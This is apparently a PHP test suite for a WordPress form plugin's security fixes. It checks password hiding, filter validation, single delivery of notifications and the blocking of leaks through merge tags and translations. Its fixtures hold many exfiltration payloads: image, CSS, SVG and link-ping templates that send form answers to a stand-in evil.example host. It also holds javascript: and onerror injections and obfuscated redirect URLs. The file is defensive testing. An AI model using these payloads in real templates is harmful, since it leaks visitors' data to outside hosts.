<?php
/**
 * What must not get through: the attacks and mistakes of the second review (plan, sections 18 and 20).
 *
 * @package OpenForms
 */

require __DIR__ . '/helpers.php';
require __DIR__ . '/isolate.php';

use OpenForms\Entries;
use OpenForms\Extras;
use OpenForms\Forms;
use OpenForms\Merge_Tags;
use OpenForms\Submission;
use OpenForms\Translations;

global $wpdb;
add_filter( 'openforms_send_after_response', '__return_false' );
opf_isolate( 'opfguard ' );
wp_using_ext_object_cache( true );
wp_set_current_user( 1 );

$evil = 'https://evil.example/p';
$run  = strtolower( wp_generate_password( 6, false ) );

$send = function ( $id, array $values, array $post = array(), $trusted = false ) {
	return Submission::process(
		$id,
		$post + array(
			'opf'         => $values,
			'opf_token'   => Submission::token( $id ),
			'opf_signals' => wp_json_encode( array( 'keys' => 9, 'pointer' => 2, 'ms' => 20000 ) ),
		),
		array(
			'js'      => true,
			'ip'      => wp_rand( 11, 99 ) . '.' . wp_rand( 1, 250 ) . '.7.7',
			'trusted' => $trusted,
			'skip_spam' => $trusted,
		)
	);
};

$id  = opf_form(
	array(
		'title'         => "opfguard $run",
		'language'      => 'en_US',
		'fields'        => array(
			array( 'key' => 'email', 'type' => 'email', 'label' => 'E-mail' ),
			array( 'key' => 'text', 'type' => 'textarea', 'label' => 'Message' ),
			array( 'key' => 'pass', 'type' => 'password', 'label' => 'Password' ),
			array( 'key' => 'extra', 'type' => 'text', 'label' => 'Extra', 'logic' => array( array( 'action' => 'show', 'when' => array( 'match' => 'all', 'rules' => array( array( 'field' => 'text', 'op' => 'is', 'value' => 'more' ) ) ) ) ) ),
		),
		'notifications' => array( array( 'id' => 'n111111', 'name' => 'o', 'enabled' => true, 'to' => array( "owner-$run@opfguard.test" ), 'subject' => 'guard', 'message' => '{all_fields}' ) ),
		'confirmations' => array( array( 'id' => 'c111111', 'type' => 'message', 'message' => '<p>Thank you. <a href="https://docs.example/help" title="Help">Help</a></p>' ) ),
	),
	true
);
$doc = Forms::published( $id );

// ---------------------------------------------------------------- H1: no password, no hash, no key in a hook.
$seen = array();
foreach ( array( 'openforms_before_validate', 'openforms_validate', 'openforms_extra_errors', 'openforms_entry_meta', 'openforms_before_save', 'openforms_entry_data', 'openforms_entry_created', 'openforms_spam_reasons' ) as $hook ) {
	add_filter(
		$hook,
		function ( ...$args ) use ( $hook, &$seen ) {
			$seen[ $hook ] = wp_json_encode( $args );
			return isset( $args[0] ) ? $args[0] : null;
		},
		10,
		6
	);
}
$out = $send( $id, array( 'email' => "a-$run@opfguard.test", 'text' => 'hello there', 'pass' => 'S3cret-Plain-Word' ) );
opf_eq( 'ok', $out['status'], 'H1: sent' );
foreach ( $seen as $hook => $json ) {
	opf_ok( false === strpos( $json, 'S3cret-Plain-Word' ), "H1: $hook gets no password" );
	opf_ok( false === strpos( $json, 'email_hash' ) && false === strpos( $json, 'submission_key' ), "H1: $hook gets no hash and no key" );
}
opf_eq( 8, count( $seen ), 'H1: every hook was reached' );
$stored = Entries::get( $out['_entry'] );
opf_ok( '' !== $stored['email_hash'] && '' !== (string) $stored['submission_key'], 'H1: both are stored all the same' );
opf_eq( 'set', $stored['data']['pass'], 'a typed password is "set"' );

// An empty password is not "set".
$empty = $send( $id, array( 'email' => "b-$run@opfguard.test", 'text' => 'no password', 'pass' => '' ) );
opf_eq( '', (string) ( Entries::get( $empty['_entry'] )['data']['pass'] ?? '' ), 'an empty password is not "set"' );

// ---------------------------------------------------------------- M7: a filter cannot store a status that is none.
$bad = function ( $record ) {
	$record['status'] = 'zzz';
	return $record;
};
add_filter( 'openforms_entry_data', $bad );
$odd = $send( $id, array( 'email' => "c-$run@opfguard.test", 'text' => 'odd status' ) );
remove_filter( 'openforms_entry_data', $bad );
opf_eq( 'new', Entries::get( $odd['_entry'] )['status'], 'M7: the status stays one that exists' );

// ---------------------------------------------------------------- M9: what was not stored is said.
$dropped = $send( $id, array( 'email' => "d-$run@opfguard.test", 'text' => 'less', 'extra' => 'never shown' ), array(), true );
opf_eq( 'ok', $dropped['status'], 'M9: sent ' . wp_json_encode( $dropped ) );
opf_eq( array( 'extra' ), isset( $dropped['_ignored'] ) ? $dropped['_ignored'] : null, 'M9: the hidden field is named' );

// ---------------------------------------------------------------- M5: the list has the data of plugins.
$meta = function ( $data ) {
	return array( 'guard' => array( 'seen' => 'yes' ) );
};
add_filter( 'openforms_entry_meta', $meta );
$with = $send( $id, array( 'email' => "e-$run@opfguard.test", 'text' => 'with data' ) );
remove_filter( 'openforms_entry_meta', $meta );
$list = Entries::query( array( 'form' => $id ) );
$mine = array_column( $list['items'], null, 'id' );
opf_eq( array( 'guard' => array( 'seen' => 'yes' ) ), $mine[ $with['_entry'] ]['meta'] ?? null, 'M5: meta in the list' );
opf_eq( array(), $mine[ $odd['_entry'] ]['meta'] ?? null, 'M5: none where there is none' );

// ---------------------------------------------------------------- M6: delivered once.
$created = 0;
$count   = function () use ( &$created ) {
	$created++;
};
add_action( 'openforms_entry_created', $count );
$mail = function ( $entry ) use ( $wpdb ) {
	return (int) $wpdb->get_var( $wpdb->prepare( "SELECT COUNT(*) FROM %i WHERE entry_id = %d", $wpdb->prefix . 'opf_mail', $entry ) );
};
$once = $odd['_entry'];
opf_eq( 1, $mail( $once ), 'M6: one notification' );
Entries::set_status( $once, 'quarantine' );
Entries::set_status( $once, 'new' );
opf_eq( array( 1, 0, 'new' ), array( $mail( $once ), $created, Entries::get( $once )['status'] ), 'M6: moved by hand and back, nothing again' );
// A message the filter held is delivered when it is released, and only the first time.
$hold = function ( $record ) {
	$record['status'] = 'quarantine';
	return $record;
};
add_filter( 'openforms_entry_data', $hold );
$held = $send( $id, array( 'email' => "f-$run@opfguard.test", 'text' => 'held back' ) )['_entry'];
remove_filter( 'openforms_entry_data', $hold );
$created = 0;
Entries::release( $held );
Entries::set_status( $held, 'quarantine' );
Entries::release( $held );
opf_eq( array( 1, 1 ), array( $mail( $held ), $created ), 'M6: released twice, delivered once' );
// One a filter marked as spam: nothing until the owner says it is good.
$spam = function ( $record ) {
	$record['status'] = 'spam';
	return $record;
};
add_filter( 'openforms_entry_data', $spam );
$created = 0;
$junk    = $send( $id, array( 'email' => "g-$run@opfguard.test", 'text' => 'marked as spam' ) )['_entry'];
remove_filter( 'openforms_entry_data', $spam );
opf_eq( array( 0, 0 ), array( $mail( $junk ), $created ), 'M6: spam is not delivered' );
Entries::judge( $junk, false );
opf_eq( array( 1, 1 ), array( $mail( $junk ), $created ), 'M6: delivered when the owner says it is good' );
remove_action( 'openforms_entry_created', $count );

// ---------------------------------------------------------------- H5: a filter that is not understood.
$bad_filters = array(
	array( 'status' => 'quarantined' ),
	array( 'status' => array( 'new', 'nwe' ) ),
	array( 'status' => array() ),
	array( 'from' => '2099/01/01' ),
	array( 'to' => '2026-02-30' ),
	array( 'field' => 'email' ),
	array( 'value' => 'x' ),
	array( 'field' => array( 'email' ), 'value' => 'x' ),
	array( 'search' => array( 'x' ) ),
	array( 'form' => 'abc' ),
	array( 'order' => 'sideways' ),
	array( 'frm' => 1 ),
);
foreach ( $bad_filters as $args ) {
	$found = Entries::query( $args );
	$name  = wp_json_encode( $args );
	opf_ok( is_wp_error( $found ) && 0 === strpos( $found->get_error_code(), 'opf_' ), "H5: $name is an error" );
	list( $sql, $params ) = Entries::where( $args );
	opf_eq( '1=0', $sql, "H5: $name matches nothing for a caller that does not check" );
}
$found = Entries::query( array( 'form' => (string) $id, 'field' => 'text', 'value' => 'hello there', 'status' => '', 'search' => '', 'from' => '', 'order' => 'ASC' ) );
opf_eq( 1, is_wp_error( $found ) ? $found : $found['total'], 'H5: empty means not asked' );
$n = $send( $id, array( 'email' => "h-$run@opfguard.test", 'text' => '5' ) )['_entry'];
opf_eq( array( $n ), array_column( (array) Entries::query( array( 'form' => $id, 'field' => 'text', 'value' => 5 ) )['items'], 'id' ), 'H5: a number is a value' );
$request = new WP_REST_Request( 'GET', '/openforms/v1/admin/entries' );
$request->set_query_params( array( 'status' => 'quarantined' ) );
opf_eq( 400, rest_do_request( $request )->get_status(), 'H5: the panel gets the error' );

// The panel downloads with everything that stands in the address.
$address = array(
	'action'   => 'opf_export',
	'_wpnonce' => 'abc',
	'format'   => 'json',
	'form'     => (string) $id,
	'status'   => '',
);
$file    = fopen( 'php://temp', 'w+' );
OpenForms\Exporter::write( 'json', OpenForms\Exporter::filters( $address ), $file );
rewind( $file );
opf_ok( false !== strpos( stream_get_contents( $file ), 'hello there' ), 'H5: the export of the panel is not empty' );

// ---------------------------------------------------------------- H3, H4 root: answers never leave by an address that loads.
$ctx  = array(
	'doc'   => $doc,
	'entry' => array(
		'id'         => 77,
		'data'       => array( 'email' => 'victim@opfguard.test', 'text' => 'LEAKME" onerror="x' ),
		'source_url' => 'https://site.example/LEAKPAGE',
		'created_at' => '2026-01-01 00:00:00',
		'lang'       => 'en_US',
	),
	'lang'  => 'en_US',
);
$loads = array(
	'<img src="' . $evil . '?m={field:email}&t={field:text}">',
	'<img src=' . $evil . '?m={field:text}>',
	'<img src="{field:text}">',
	'<img src="' . $evil . '?m={field:email}" srcset="' . $evil . '?{field:text} 1x, x.png 2x">',
	'<div style="background:url(\'' . $evil . '?{field:text}\')">a</div>',
	'<div style="background:url(' . $evil . '?&#63;{field:text})">a</div>',
	'<img src="' . $evil . '?a=1&amp;b={page:url}">',
	'<video poster="' . $evil . '?{field:text}"></video>',
	'<table background="' . $evil . '?{field:text}"><tr><td>a</td></tr></table>',
	'<svg><image href="' . $evil . '?{field:text}" /></svg>',
	'<img src="' . $evil . '?{field:{entry:id}}{field:text}">',
	'<img' . "\n" . 'src' . "\n" . '=' . "\n" . '"' . $evil . "\n" . '?{field:text}">',
	'<img {field:text}>',
	'<img data-src="' . $evil . '?{field:text}" class="{field:text}" id="{field:text}">',
	'<!--[if mso]><img src="' . $evil . '?{field:text}"><![endif]-->',
	'<p title="{field:text}"></p><img src="' . $evil . '?{all_fields}">',
);
foreach ( $loads as $template ) {
	$html = Merge_Tags::html( $template, $ctx );
	$leak = false;
	$p    = new WP_HTML_Tag_Processor( $html );
	while ( $p->next_tag() ) {
		foreach ( (array) $p->get_attribute_names_with_prefix( '' ) as $name ) {
			$value = (string) $p->get_attribute( $name );
			if ( ! in_array( $name, array( 'href', 'alt', 'title', 'aria-label' ), true ) && preg_match( '/victim|LEAK|onerror/i', $name . $value ) ) {
				$leak = true;
			}
		}
		if ( null !== $p->get_attribute( 'onerror' ) ) {
			$leak = true;
		}
	}
	if ( preg_match_all( '/<!--.*?-->/s', $html, $comments ) ) {
		$leak = $leak || (bool) preg_match( '/victim|LEAK/i', implode( '', $comments[0] ) );
	}
	opf_ok( ! $leak, 'H3/H4: nothing leaves through ' . $template . ' => ' . $html );
}
$html = Merge_Tags::html( '<p>Hello {field:email}, <a href="https://site.example/s?m={field:email}">here</a> <a href="mailto:{field:email}">write</a></p>', $ctx );
opf_ok( false !== strpos( $html, 'Hello victim@opfguard.test' ) && false !== strpos( $html, 'href="https://site.example/s?m=victim@opfguard.test"' ) && false !== strpos( $html, 'href="mailto:victim@opfguard.test"' ), 'H3/H4: text and links of the owner keep working: ' . $html );
$html = Merge_Tags::html( '<a href="{field:text}">x</a>', array( 'entry' => array( 'data' => array( 'text' => 'javascript:alert(1)' ) ) + $ctx['entry'] ) + $ctx );
opf_ok( false === stripos( $html, 'javascript:' ), 'H3/H4: an answer is never a script address: ' . $html );
$html = Merge_Tags::html( '<img src="{site:url}logo.png" alt="{form:title}">{all_fields}', $ctx );
opf_ok( false !== strpos( $html, 'logo.png' ) && false !== strpos( $html, esc_url( home_url( '/' ) ) ) && false !== strpos( $html, '<table' ), 'H3/H4: tags of the site still work anywhere: ' . $html );

foreach ( array( '<div style="background:u\\72l(//evil.test/?{field:text})">a</div>', '<img src="/&#10;/evil.test/?{field:text}">', "<img src=\"/\t/evil.test/?{field:text}\">" ) as $template ) {
	$html = Merge_Tags::html( $template, $ctx );
	opf_ok( false === strpos( $html, 'LEAK' ), 'nothing in an address however it is written: ' . $html );
}
// The answers in the address of a redirect stay in its query.
$to        = array(
	'fields'        => $doc['fields'],
	'language'      => 'en_US',
	'confirmations' => array( array( 'id' => 'c222222', 'type' => 'url', 'url' => 'https://site.example/thanks?m={field:text}', 'message' => '' ) ),
) + $doc;
$there     = array( 'data' => array( 'text' => "x\r\n\t/\\evil.test#&u=//evil.test" ) ) + $ctx['entry'];
$picked    = OpenForms\Confirmation::pick( $to, $there );
$pieces    = wp_parse_url( $picked[1]['url'] );
opf_ok( 'site.example' === $pieces['host'] && '/thanks' === $pieces['path'] && ! preg_match( '/[\s\\\\]|evil\.test\//', $pieces['query'] ) && ! isset( $pieces['fragment'] ), 'a redirect keeps its host: ' . $picked[1]['url'] );

// ---------------------------------------------------------------- H4: a translation has the shape of its original.
add_role( 'opfguard_tr', 'opfguard translator', array( 'read' => true, 'opf_translate_forms' => true ) );
$user = wp_create_user( "opfguard-$run", wp_generate_password(), "tr-$run@opfguard.test" );
( new WP_User( $user ) )->set_role( 'opfguard_tr' );
wp_set_current_user( $user );
$path    = 'confirmation.c111111.message';
$attacks = array(
	'<img src="' . $evil . '?m={field:email}&t={field:text}">',
	'<p>Grazie. <img src="' . $evil . '"></p>',
	'<p>Grazie {field:email}</p>',
	'<p>Grazie. <a href="' . $evil . '">Aiuto</a></p>',
	'<p>Grazie. <a href="//evil.example">Aiuto</a></p>',
	'<p>Grazie. <a href="/\\evil.example">Aiuto</a></p>',
	'<p>Grazie. <a href="javascript:alert(1)">Aiuto</a></p>',
	'<p>Grazie. <a href="/aiuto?m={field:email}">Aiuto</a></p>',
	'<p>Grazie. <a href="https://docs.example/help" ping="' . $evil . '">Aiuto</a></p>',
	'<p style="background:url(' . $evil . ')">Grazie</p>',
	'<p>Grazie. Scrivi a ' . $evil . '</p>',
	'<p>Grazie. Vai su www.evil.example</p>',
	'<p>Grazie. [Aiuto](' . $evil . ')</p>',
	'<p>Grazie [gallery ids="1"]</p>',
	'<!--[if mso]><img src="' . $evil . '"><![endif]--><p>Grazie</p>',
	'<style>body{background:url(' . $evil . ')}</style><p>Grazie</p>',
	// A browser drops tabs and line breaks in an address and reads a backslash as a slash.
	"<p><a href=\"/\t/evil.test/x\">Aiuto</a></p>",
	'<p><a href="/&#10;/evil.test/x">Aiuto</a></p>',
	'<p><a href="/&#10/evil.test/x">Aiuto</a></p>',
	'<p><a href="/&#x09/evil.test/x">Aiuto</a></p>',
	'<p><a href="/&Tab;/evil.test/x">Aiuto</a></p>',
	'<p><a href="/\\evil.test">Aiuto</a></p>',
	"<p><a href=\"ht\ntps:evil.test\">Aiuto</a></p>",
	'<p><a href="ht&NewLine;tps://evil.test">Aiuto</a></p>',
	'<p><a href="https:evil.test">Aiuto</a></p>',
	'<p><a href=" //evil.test">Aiuto</a></p>',
	'<p style="background:u\\72l(//evil.test/x)">Grazie</p>',
	'<p>Grazie [Aiuto](/&#9;/evil.test)</p>',
	"<p>Grazie [Aiuto](/\t/evil.test)</p>",
	'<p>Grazie [Aiuto](/\\evil.test)</p>',
);
foreach ( $attacks as $text ) {
	$done = Translations::save( $id, 'it_IT', array( $path => $text ) );
	$data = is_wp_error( $done ) ? (array) $done->get_error_data() : array();
	$kept = is_wp_error( $done ) ? '' : (string) ( Translations::get( $id, 'it_IT' )[ $path ]['text'] ?? '' );
	if ( '' !== $kept && version_compare( get_bloginfo( 'version' ), '6.6', '<' ) && preg_match( '~^<p><a href="/&amp;(#10|#x09|Tab;)/evil\.test/x">Aiuto</a></p>$~', $kept ) ) {
		// An older WordPress writes these entities as plain text: the link stays on this site.
		opf_ok( true, "H4: harmless as WordPress keeps it: $kept" );
		Translations::save( $id, 'it_IT', array( $path => '' ) );
		continue;
	}
	opf_ok( is_wp_error( $done ) && isset( $data['paths'][ $path ] ) && is_string( $data['paths'][ $path ] ), "H4: refused with a reason: $text" );
}
opf_eq( array(), Translations::get( $id, 'it_IT' ), 'H4: nothing was saved' );
$done = Translations::save( $id, 'it_IT', array( $path => '<p>Grazie. <a href="/aiuto" title="Aiuto">Aiuto</a></p>', 'field.text.label' => 'Messaggio [facoltativo]' ) );
opf_eq( true, $done, 'H4: an honest translation is saved, with an address of this site' );
$done = Translations::save( $id, 'it_IT', array( 'field.email.label' => 'Posta', $path => '<img src="' . $evil . '">' ) );
opf_ok( is_wp_error( $done ) && ! isset( Translations::get( $id, 'it_IT' )['field.email.label'] ), 'H4: one refused text, nothing of that save is written' );
$log = OpenForms\Form_Log::read( $id );
opf_ok( $log && false !== strpos( $log[0]['text'], 'it_IT' ) && false !== strpos( $log[0]['user'], "opfguard-$run" ), 'H4: the save is in the history with the user' );
opf_eq( array(), Translations::get( $id, array() ), 'M8: a locale that is none' );
wp_set_current_user( 1 );

// ---------------------------------------------------------------- section 20: the check of another plugin breaks.
$broken = function () {
	throw new \Error( 'boom' );
};
add_filter( 'openforms_extra_errors', $broken );
$out = $send( $id, array( 'email' => "i-$run@opfguard.test", 'text' => 'unchecked' ) );
remove_filter( 'openforms_extra_errors', $broken );
opf_eq( 'ok', $out['status'], '20: the message is kept' );
$entry = Entries::get( $out['_entry'] );
opf_eq( array( 'openforms_extra_errors' ), Extras::unchecked( $entry ), '20: the entry says which check' );
opf_ok( false !== strpos( implode( ' ', array_column( Entries::notes( $entry['id'] ), 'text' ) ), 'openforms_extra_errors' ), '20: and has a note' );
$body = (string) $wpdb->get_var( $wpdb->prepare( 'SELECT CONCAT(body_html, body_text) FROM %i WHERE entry_id = %d', $wpdb->prefix . 'opf_mail', $entry['id'] ) );
opf_eq( 2, substr_count( $body, 'openforms_extra_errors' ), '20: the notification says it, in both forms' );
$health = OpenForms\Mail_Cron::test_checks();
opf_ok( 'recommended' === $health['status'] && false !== strpos( $health['description'], 'openforms_extra_errors' ), '20: Site Health warns' );
$forge = function () {
	return array( 'openforms' => array( 'unchecked' => array( 'x' ) ) );
};
add_filter( 'openforms_entry_meta', $forge );
$out = $send( $id, array( 'email' => "j-$run@opfguard.test", 'text' => 'forged' ) );
remove_filter( 'openforms_entry_meta', $forge );
opf_eq( array(), Extras::unchecked( Entries::get( $out['_entry'] ) ), '20: a plugin cannot write that mark' );

// ---------------------------------------------------------------- what OpenTranslate is told.
$ot    = OpenForms\Compat\Opentranslate::args();
$small = opf_form(
	array(
		'title'    => "opfguard small $run",
		'language' => 'en_US',
		'fields'   => array( array( 'key' => 'name', 'type' => 'text', 'label' => 'Name' ) ),
	),
	true
);
$state = function () use ( $ot, $small ) {
	$items = $ot['items']( array( 'ids' => array( $small ), 'page' => 1, 'per_page' => 5 ) );
	return $items['items'][0]['status']['it'] ?? 'missing';
};
$all   = array();
foreach ( Translations::texts( $small ) as $path => $row ) {
	$all[ $path ] = 'it ' . $row['text'];
}
Translations::save( $small, 'fr_FR', array( 'title' => 'x' ) );
$doc                            = Forms::get( $small )['doc'];
$doc['languages'][]             = 'it_IT';
Forms::save( $small, $doc );
Forms::publish( $small );
opf_eq( 'missing', $state(), 'OT: nothing translated' );
Translations::save( $small, 'it_IT', array( 'title' => 'Titolo' ) );
opf_eq( 'pending', $state(), 'OT: half translated is pending' );
Translations::save( $small, 'it_IT', $all );
opf_eq( 'done', $state(), 'OT: all of it, seen by visitors' );
$doc                = Forms::get( $small )['doc'];
$doc['fields'][0]['required'] = true;
Forms::save( $small, $doc );
Translations::save( $small, 'it_IT', array( 'title' => 'Titolo nuovo' ) );
opf_eq( 'draft', $state(), 'OT: complete and waiting in the draft' );
$ot['can']( $small );
$before = $wpdb->num_queries;
opf_ok( $ot['can']( $small ) && $ot['can']( $id ) && $wpdb->num_queries === $before, 'OT: asking again costs no query' );
opf_ok( ! $ot['can']( 999999999 ), 'OT: not for a form that is not there' );

// ---------------------------------------------------------------- M-A: an answer that is none, and one that erases.
$n      = 0;
$mail   = function () use ( $run, &$n ) {
	$n++;
	return array( 'email' => "ma$n-$run@opfguard.test", 'text' => "answer $n" );
};
foreach ( array( 'null' => null, 'a string' => 'x', 'true' => true, 'false' => false, 'an object' => new \stdClass(), 'an error' => new \WP_Error( 'x', 'y' ) ) as $label => $value ) {
	foreach ( array( 'openforms_extra_errors', 'openforms_entry_meta' ) as $hook ) {
		$odd = static function () use ( $value ) {
			return $value;
		};
		add_filter( $hook, $odd );
		$out = $send( $id, $mail() );
		opf_ok( remove_filter( $hook, $odd ) && ! has_filter( $hook, $odd ), "M-A: the listener can be removed ($hook)" );
		opf_eq( array( $hook ), 'ok' === $out['status'] ? Extras::unchecked( Entries::get( $out['_entry'] ) ) : $out, "M-A: $label from $hook is no check" );
	}
}
$says   = static function ( $errors ) {
	$errors['consent'] = 'Please agree.';
	return $errors;
};
foreach ( array( 'null' => null, 'an empty list' => array() ) as $label => $value ) {
	$erases = static function () use ( $value ) {
		return $value;
	};
	add_filter( 'openforms_extra_errors', $says, 10 );
	add_filter( 'openforms_extra_errors', $erases, 20 );
	$out = $send( $id, $mail() );
	opf_eq( array( 'consent' => 'Please agree.' ), $out['extra'] ?? $out['status'], "M-A: a later $label does not erase an error" );
	remove_filter( 'openforms_extra_errors', $says, 10 );
	remove_filter( 'openforms_extra_errors', $erases, 20 );
}
$got    = array();
$first  = static function () {
	throw new \Error( 'boom' );
};
$second = static function ( $meta, $form_id, $request, $context ) use ( &$got ) {
	$got         = array( current_filter(), $form_id, isset( $request['opf'] ), isset( $context['lang'] ), func_num_args() );
	$meta['aaa'] = array( 'v' => 1 );
	return $meta;
};
$third  = static function () {
	return array( 'bbb' => array( 'v' => 2 ) );
};
add_filter( 'openforms_entry_meta', $first, 5 );
add_filter( 'openforms_entry_meta', $second, 10, 4 );
add_filter( 'openforms_entry_meta', $third, 30, 0 );
$out  = $send( $id, $mail() );
$meta = Entries::get( $out['_entry'] )['meta'];
opf_eq( array( 'openforms_entry_meta', $id, true, true, 4 ), $got, 'M-A: asked as WordPress asks, also after one that threw' );
opf_eq( array( array( 'v' => 1 ), array( 'v' => 2 ), array( 'openforms_entry_meta' ) ), array( $meta['aaa'] ?? null, $meta['bbb'] ?? null, $meta['openforms']['unchecked'] ?? null ), 'M-A: every answer is kept' );
remove_filter( 'openforms_entry_meta', $first, 5 );
remove_filter( 'openforms_entry_meta', $second, 10 );
remove_filter( 'openforms_entry_meta', $third, 30 );
opf_ok( ! has_filter( 'openforms_entry_meta', $first ) && ! has_filter( 'openforms_entry_meta', $second ) && ! has_filter( 'openforms_entry_meta', $third ), 'M-A: each listener is back in its own place' );

// A call inside a call finds only what its own listeners say.
$inner  = null;
$nested = static function ( $errors, $form_id ) use ( &$inner ) {
	if ( 1 === $form_id ) {
		$errors['first'] = 'of the first';
	} else {
		$errors['second'] = 'of the second';
	}
	return $errors;
};
$calls  = static function ( $errors, $form_id ) use ( &$inner ) {
	if ( 1 === $form_id ) {
		$inner = Extras::errors( 2, array(), array() );
	}
	return $errors;
};
add_filter( 'openforms_extra_errors', $nested, 10, 2 );
add_filter( 'openforms_extra_errors', $calls, 20, 2 );
$outer = Extras::errors( 1, array(), array() );
remove_filter( 'openforms_extra_errors', $nested, 10 );
remove_filter( 'openforms_extra_errors', $calls, 20 );
opf_eq( array( array( 'first' => 'of the first' ), array( 'second' => 'of the second' ) ), array( $outer, $inner ), 'M-A: nothing passes from one call into another' );

// A plugin that builds the id of its box from the instance: a forged one must not lose its error.
$box = static function ( $errors, $form_id, $request, $context ) {
	$errors[ $context['instance'] . '-consent' ] = 'Please agree.';
	return $errors;
};
add_filter( 'openforms_extra_errors', $box, 10, 4 );
foreach ( array( '1', '_x', '-x', '', str_repeat( 'a', 500 ), array( 'opf-1' ), 'opf-999999', "opf-$id-2<b>" ) as $sent ) {
	$out = $send( $id, $mail(), array( 'opf_instance' => $sent ) );
	opf_eq( array( "opf-$id-consent" => 'Please agree.' ), $out['extra'] ?? $out['status'], 'M-A: a forged instance ' . wp_json_encode( $sent ) );
}
$out = $send( $id, $mail(), array( 'opf_instance' => "opf-$id-417" ) );
opf_eq( array( "opf-$id-417-consent" ), array_keys( $out['extra'] ?? array() ), 'M-A: an instance that is printed is kept' );
remove_filter( 'openforms_extra_errors', $box, 10 );
$bad = static function () {
	return array(
		'1-consent' => 'First.',
		'a b'       => 'Second.',
		'good'      => 'Third.',
		7           => 'Fourth.',
	);
};
add_filter( 'openforms_extra_errors', $bad );
$found = Extras::errors( 5, array(), array() );
remove_filter( 'openforms_extra_errors', $bad );
opf_eq(
	array(
		'opf-5-form'   => 'First.',
		'opf-5-form-2' => 'Second.',
		'good'         => 'Third.',
		'opf-5-form-3' => 'Fourth.',
	),
	$found,
	'M-A: an error is never dropped for its id: it is said of the form'
);

// ---------------------------------------------------------------- M-C: a filtered record that cannot be saved.
foreach ( array( 'data', 'lang', 'source_url' ) as $part ) {
	$spoil = static function ( $record ) use ( $part ) {
		$record[ $part ] = 'data' === $part ? array( 'text' => "bad \xff\xfe" ) : "\xff\xfe";
		return $record;
	};
	add_filter( 'openforms_entry_data', $spoil );
	$out = $send( $id, array( 'email' => "mc-$part-$run@opfguard.test", 'text' => "kept $part" ) );
	remove_filter( 'openforms_entry_data', $spoil );
	$entry = 'ok' === $out['status'] ? Entries::get( $out['_entry'] ) : null;
	opf_eq( "kept $part", $entry['data']['text'] ?? $out['status'], "M-C: the message is stored ($part)" );
	if ( $entry && 'data' === $part ) {
		opf_ok( false !== strpos( implode( ' ', array_column( Entries::notes( $entry['id'] ), 'text' ) ), 'openforms_entry_data' ), 'M-C: and a note says so' );
	}
}

$deep = static function ( $record ) {
	$record['data']['text'] = array( 'a' => array( 'b' => "bad \xff" ) );
	return $record;
};
add_filter( 'openforms_entry_data', $deep );
$out = $send( $id, array( 'email' => "mc-deep-$run@opfguard.test", 'text' => 'kept deep' ) );
remove_filter( 'openforms_entry_data', $deep );
$entry = Entries::get( $out['_entry'] );
opf_eq( 'kept deep', $entry['data']['text'], 'M-C: invalid text deep inside an array' );
opf_ok( false !== strpos( implode( ' ', array_column( Entries::notes( $entry['id'] ), 'text' ) ), 'openforms_entry_data' ), 'M-C: with its note' );

// ---------------------------------------------------------------- M-B: runs of integrations that are late or gave up.
$jobs   = $wpdb->prefix . 'opf_jobs';
$said   = static function () {
	$health = OpenForms\Mail_Cron::test_mail();
	return preg_match_all( '/(\d+) runs? of integrations/', $health['description'], $m ) ? array_map( 'intval', $m[1] ) : array();
};
$wpdb->query( $wpdb->prepare( 'DELETE FROM %i WHERE integration = %s', $jobs, 'opfguard' ) );
$before = $said();
$job    = static function ( $entry, $status, $age, $next ) use ( $wpdb, $jobs ) {
	$wpdb->insert(
		$jobs,
		array(
			'entry_id'    => $entry,
			'form_id'     => 1,
			'integration' => 'opfguard',
			'status'      => $status,
			'attempts'    => 1,
			'last_error'  => '',
			'next_at'     => gmdate( 'Y-m-d H:i:s', time() + $next ),
			'created_at'  => gmdate( 'Y-m-d H:i:s', time() - $age ),
		)
	);
};
$job( 999999991, 'queued', 3 * DAY_IN_SECONDS, HOUR_IN_SECONDS );
$job( 999999992, 'queued', HOUR_IN_SECONDS, -20 * MINUTE_IN_SECONDS );
$job( 999999993, 'done', 3 * DAY_IN_SECONDS, -DAY_IN_SECONDS );
$job( 999999994, 'queued', HOUR_IN_SECONDS, HOUR_IN_SECONDS );
$job( 999999995, 'failed', DAY_IN_SECONDS, -HOUR_IN_SECONDS );
$health = OpenForms\Mail_Cron::test_mail();
opf_eq( 'recommended', $health['status'], 'M-B: Site Health is not good' );
$now = $said();
opf_eq( array( 2, 1 ), array( ( $now[0] ?? 0 ) - ( $before[0] ?? 0 ), ( $now[1] ?? 0 ) - ( $before[1] ?? 0 ) ), 'M-B: two late, one given up' );
$wpdb->query( $wpdb->prepare( 'DELETE FROM %i WHERE integration = %s', $jobs, 'opfguard' ) );

// ---------------------------------------------------------------- leave nothing.
require_once ABSPATH . 'wp-admin/includes/user.php';
wp_delete_user( $user );
remove_role( 'opfguard_tr' );
delete_option( 'opf_unchecked' );
$wpdb->query( $wpdb->prepare( 'DELETE FROM %i WHERE recipient LIKE %s', $wpdb->prefix . 'opf_mail', '%@opfguard.test' ) );
opf_done();
